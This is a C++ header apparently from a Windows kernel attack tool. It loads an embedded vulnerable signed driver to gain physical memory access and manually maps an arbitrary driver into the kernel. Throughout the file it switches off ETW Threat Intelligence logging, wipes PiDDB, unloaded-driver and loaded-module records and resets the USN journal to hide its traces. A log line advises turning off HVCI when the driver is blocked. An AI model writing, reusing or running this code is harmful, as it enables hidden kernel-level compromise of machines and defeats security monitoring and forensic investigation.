#pragma once
#include "VulnDriverBytes.h"

#define VULN_DRIVER_BYTES VulnDriverBytes
#define VULN_DRIVER_SIZE  sizeof(VulnDriverBytes)
#include "ServiceLoader.h"
#include "PhysicalMemory.h"
#include "PageTableWalker.h"
#include "KernelMapper.h"
#include "TraceCleaner.h"
#include <functional>
#include <winternl.h>
#include <winioctl.h>

#ifndef FILE_ANY_ACCESS
#define FILE_ANY_ACCESS 0
#endif

namespace Byovd {

using LogFn = std::function<void(const wchar_t*)>;
static LogFn g_log = [](const wchar_t*) {};
static LogFn g_logFile = [](const wchar_t*) {};
void SetLog(LogFn fn) { g_log = fn; }
void SetLogFile(LogFn fn) {
    g_logFile = fn;
    KMapper::SetLog(fn);       // sub-module verbose → file only
}

static SvcLoader::DriverService* g_activeSvc = nullptr;

void CrashCleanup() {
    auto* svc = g_activeSvc;
    if (svc) {
        g_activeSvc = nullptr;
        svc->Unload();
    }
}

// LDR_DATA_TABLE_ENTRY offsets (Windows 10/11 x64)
constexpr uint64_t OFF_LDR_INLOADORDER = 0x00;  // LIST_ENTRY InLoadOrderLinks
constexpr uint64_t OFF_LDR_FULLDLLNAME = 0x48;  // UNICODE_STRING FullDllName
constexpr uint64_t OFF_LDR_BASEDLLNAME = 0x58;  // UNICODE_STRING BaseDllName

class Mapper {
public:
    static bool IsDriverAlreadyLoaded() {
        HANDLE h = CreateFileW(L"\\\\.\\WNBIOS",
            FILE_ANY_ACCESS, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != nullptr && h != INVALID_HANDLE_VALUE) {
            CloseHandle(h);
            return true;
        }
        return false;
    }

    // walk PsLoadedModuleList (kernel doubly-linked list of LDR_DATA_TABLE_ENTRY)
    // find the entry whose BaseDllName matches drvFileName, zero both name fields
    static bool ClearLdrEntry(PTWalk::PageTableWalker& walker,
                              uint64_t ntBase,
                              const KMapper::ExportTable& ntExports,
                              const wchar_t* drvFileName)
    {
        uint64_t psLoadedModuleList = KMapper::ResolveExportByName(ntExports, "PsLoadedModuleList");
        if (!psLoadedModuleList) {
            g_log(L"[!] PsLoadedModuleList export not found");
            return false;
        }

        {
            wchar_t d[128];
            wsprintfW(d, L"[+] PsLoadedModuleList: 0x%I64X", psLoadedModuleList);
            g_logFile(d);
        }

        // PsLoadedModuleList is itself the LIST_ENTRY head (Flink at +0, Blink at +8)
        uint64_t headFlink = 0;
        if (!walker.ReadVirtual(psLoadedModuleList, &headFlink, 8) || !headFlink) {
            g_log(L"[!] cant read PsLoadedModuleList head");
            return false;
        }

        // target name length in bytes (wchar_t count * 2)
        size_t targetLen = wcslen(drvFileName);

        uint64_t current = headFlink;
        uint32_t walked = 0;
        constexpr uint32_t MAX_WALK = 512;

        while (current != psLoadedModuleList && walked < MAX_WALK) {
            walked++;

            // LDR_DATA_TABLE_ENTRY starts at InLoadOrderLinks (offset 0)
            // BaseDllName is UNICODE_STRING at +0x58: Length(2) MaxLength(2) pad(4) Buffer(8)
            uint16_t nameLen = 0;
            walker.ReadVirtual(current + OFF_LDR_BASEDLLNAME, &nameLen, 2);

            if (nameLen > 0 && nameLen <= 512) {
                uint64_t nameBuf = 0;
                walker.ReadVirtual(current + OFF_LDR_BASEDLLNAME + 8, &nameBuf, 8);

                if (nameBuf && nameBuf > 0xFFFF000000000000ULL) {
                    // read the unicode string content
                    wchar_t entryName[256] = {};
                    uint16_t readLen = (nameLen < 510) ? nameLen : 510;
                    walker.ReadVirtual(nameBuf, entryName, readLen);
                    entryName[readLen / 2] = L'\0';

                    // case-insensitive match
                    if (_wcsicmp(entryName, drvFileName) == 0) {
                        USHORT zero = 0;

                        // IMPORTANT: zero the string CONTENTS, never the Buffer pointer.
                        // kernel calls ExFreePool on the buffer during driver unload —
                        // NULLing the pointer causes BAD_POOL_CALLER (0xC2).
                        // set Length = 0, leave MaxLength + Buffer intact for safe free.

                        // FullDllName: read buffer pointer and length, wipe content
                        uint16_t fullLen = 0;
                        uint64_t fullBuf = 0;
                        walker.ReadVirtual(current + OFF_LDR_FULLDLLNAME, &fullLen, 2);
                        walker.ReadVirtual(current + OFF_LDR_FULLDLLNAME + 8, &fullBuf, 8);
                        if (fullBuf && fullBuf > 0xFFFF000000000000ULL && fullLen > 0 && fullLen <= 1024) {
                            std::vector<uint8_t> zeros(fullLen, 0);
                            walker.WriteVirtual(fullBuf, zeros.data(), fullLen);
                        }
                        walker.WriteVirtual(current + OFF_LDR_FULLDLLNAME, &zero, 2);

                        // BaseDllName: wipe content, set Length = 0
                        if (nameBuf && nameLen > 0) {
                            std::vector<uint8_t> zeros(nameLen, 0);
                            walker.WriteVirtual(nameBuf, zeros.data(), nameLen);
                        }
                        walker.WriteVirtual(current + OFF_LDR_BASEDLLNAME, &zero, 2);

                        {
                            wchar_t d[128];
                            wsprintfW(d, L"[+] LDR entry zeroed (walked %lu entries)", walked);
                            g_logFile(d);
                        }
                        return true;
                    }
                }
            }

            // follow Flink to next entry
            uint64_t next = 0;
            if (!walker.ReadVirtual(current, &next, 8) || !next || next == current) break;
            current = next;
        }

        {
            wchar_t d[128];
            wsprintfW(d, L"[!] LDR entry not found for driver (walked %lu entries)", walked);
            g_logFile(d);
        }
        return false;
    }

    static bool MapDriver(const uint8_t* driverBytes, size_t driverLen) {
        if (IsDriverAlreadyLoaded()) {
            g_log(L"[-] device already open, reboot if previous run crashed");
            return false;
        }

        g_log(L"[*] loading signed driver...");
        SvcLoader::DriverService svc;
        if (!svc.Load(VULN_DRIVER_BYTES, VULN_DRIVER_SIZE)) {
            DWORD err = GetLastError();
            wchar_t buf[128];
            wsprintfW(buf, L"[-] service load failed (0x%X)", err);
            g_log(buf);
            if (err == 577 || err == ERROR_INVALID_IMAGE_HASH)
                g_log(L"    blocked, disable HVCI + reboot");
            return false;
        }
        g_log(L"[+] byovd loaded");
        g_activeSvc = &svc;

        g_log(L"[*] opening phys mem...");
        PhysMem::PhysicalMemoryRW phys;
        phys.SetLog(+[](const wchar_t* msg) { g_logFile(msg); });
        if (!phys.Open()) {
            g_log(L"[-] cant open device");
            g_activeSvc = nullptr;
            svc.Unload();
            g_log(L"[+] cleaned up");
            return false;
        }
        g_log(L"[+] phys r/w ready");

        g_log(L"[*] finding CR3...");
        KMapper::ByovdMapper mapper(phys);

        uint64_t ntBase = KMapper::FindNtoskrnlBaseUsermode();
        PTWalk::g_crLog = [](const wchar_t* m) { g_logFile(m); };
        uint64_t cr3 = PTWalk::FindSystemCR3(phys, ntBase, 0, false);
        PTWalk::g_crLog = nullptr;

        if (cr3) {
            g_log(L"[+] CR3 found");
            { wchar_t b[80]; wsprintfW(b, L"[+] CR3: 0x%I64X", cr3); g_logFile(b); }
        } else {
            g_log(L"[-] CR3 not found");
            g_log(L"[*] unloading byovd...");
            g_activeSvc = nullptr;
            phys.Close();
            svc.Unload();
            g_log(L"[+] cleaned up");
            return false;
        }

        mapper.GetWalker().SetCR3(cr3);

        // init exports before mapping — needed for ETW patch
        if (!mapper.Init()) {
            g_log(L"[-] mapper init failed");
            g_log(L"[*] unloading byovd...");
            g_activeSvc = nullptr;
            phys.Close();
            svc.Unload();
            g_log(L"[+] cleaned up");
            return false;
        }

        // disable ETW Threat Intelligence before any sensitive operations
        Trace::g_log = g_logFile;
        g_log(L"[*] patching etw...");
        Trace::DisableEtwWrite(mapper.GetWalker(), mapper.GetNtBase(), mapper.GetNtExports());
        g_log(L"[+] etw patched");

        g_log(L"[*] mapping driver...");
        uint64_t base = mapper.MapDriver(driverBytes, driverLen);

        if (base) {
            g_log(L"[+] mapped");
            { wchar_t b[80]; wsprintfW(b, L"[+] mapped at 0x%I64X", base); g_logFile(b); }
        } else {
            g_log(L"[-] mapping failed");
        }

        g_log(L"[*] clearing traces...");

        // save path before unload — needed for USN journal cleanup
        std::wstring drvPathCopy = svc.GetPath();
        const wchar_t* drvFile = drvPathCopy.c_str();
        const wchar_t* slash = wcsrchr(drvFile, L'\\');
        if (slash) drvFile = slash + 1;

        // clean PiDDB/HashBucket/MmUnloadedDrivers while BYOVD is still loaded
        Trace::CleanAll(mapper.GetWalker(), mapper.GetNtBase(), drvFile);
        g_log(L"[+] traces cleaned");

        // zero LDR entry name fields for the loaded BYOVD driver
        ClearLdrEntry(mapper.GetWalker(), mapper.GetNtBase(), mapper.GetNtExports(), drvFile);
        g_log(L"[+] ldr entry cleared");

        // restore ETW after all kernel-mode trace cleanup is done
        Trace::RestoreEtwWrite(mapper.GetWalker());
        g_log(L"[+] etw restored");

        g_log(L"[*] unloading byovd...");
        g_activeSvc = nullptr;
        phys.Close();
        svc.Unload();

        // usermode cleanup: USN journal reset to remove file traces
        Trace::CleanAllUsermode(drvPathCopy.c_str());
        g_log(L"[+] usn reset");

        g_log(L"[+] done");

        return base != 0;
    }
};

} // namespace Byovd
